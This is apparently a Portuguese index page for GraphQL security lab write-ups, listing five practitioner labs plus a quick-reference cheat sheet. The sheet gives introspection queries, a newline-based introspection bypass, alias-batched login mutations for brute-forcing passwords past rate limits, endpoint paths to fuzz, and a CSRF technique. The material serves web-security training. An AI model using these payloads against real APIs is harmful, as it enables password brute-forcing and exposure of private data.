# GraphQL API Vulnerabilities — Índice de Labs

APIs GraphQL usam um único endpoint para todas as operações. Vulnerabilidades surgem de introspection habilitada, controle de acesso insuficiente em resolvedores, e aceitação de múltiplos content-types.

| # | Arquivo | Nome | Nível | Tipo |
|---|---------|------|-------|------|
| 01 | [lab-01-accessing-private-posts.md](lab-01-accessing-private-posts.md) | Accessing Private GraphQL Posts | Practitioner | Campo não exposto na UI / IDOR |
| 02 | [lab-02-accidental-exposure-private-fields.md](lab-02-accidental-exposure-private-fields.md) | Accidental Exposure of Private GraphQL Fields | Practitioner | Campo `password` no schema / credenciais |
| 03 | [lab-03-hidden-endpoint-introspection-bypass.md](lab-03-hidden-endpoint-introspection-bypass.md) | Finding a Hidden GraphQL Endpoint | Practitioner | Endpoint oculto / bypass introspection com newline |
| 04 | [lab-04-brute-force-bypass-aliases.md](lab-04-brute-force-bypass-aliases.md) | Bypassing GraphQL Brute Force Protections | Practitioner | Aliases / bypass rate limiting |
| 05 | [lab-05-csrf-via-graphql.md](lab-05-csrf-via-graphql.md) | Performing CSRF via GraphQL | Practitioner | CSRF / form-urlencoded content-type |

## Payloads de Referência Rápida

```graphql
# Confirmar endpoint GraphQL
query { __typename }

# Introspection completa
{ __schema { queryType { name } types { name fields { name type { name } } } } }

# Bypass de introspection com newline (%0a)
query{__schema%0a{queryType{name}}}

# Aliases para brute force (bypass rate limit)
mutation {
  a0: login(input:{username:"carlos",password:"password1"}){token success}
  a1: login(input:{username:"carlos",password:"password2"}){token success}
}
```

## Endpoints Comuns para Testar

```
/graphql
/api
/api/graphql
/graphql/v1
/graphiql
/graphql/console
```

## Técnicas

| Vulnerabilidade | Técnica | Impacto |
|---|---|---|
| Introspection habilitada | `__schema` query | Expõe schema completo |
| Campos privados | Query com campos extras | Credenciais, dados sensíveis |
| Endpoint oculto | Fuzzing de URLs comuns | Acesso a API não documentada |
| Rate limiting | Aliases em uma requisição | Brute force de senhas |
| CSRF | Content-type form-urlencoded | Mutations não autorizadas |
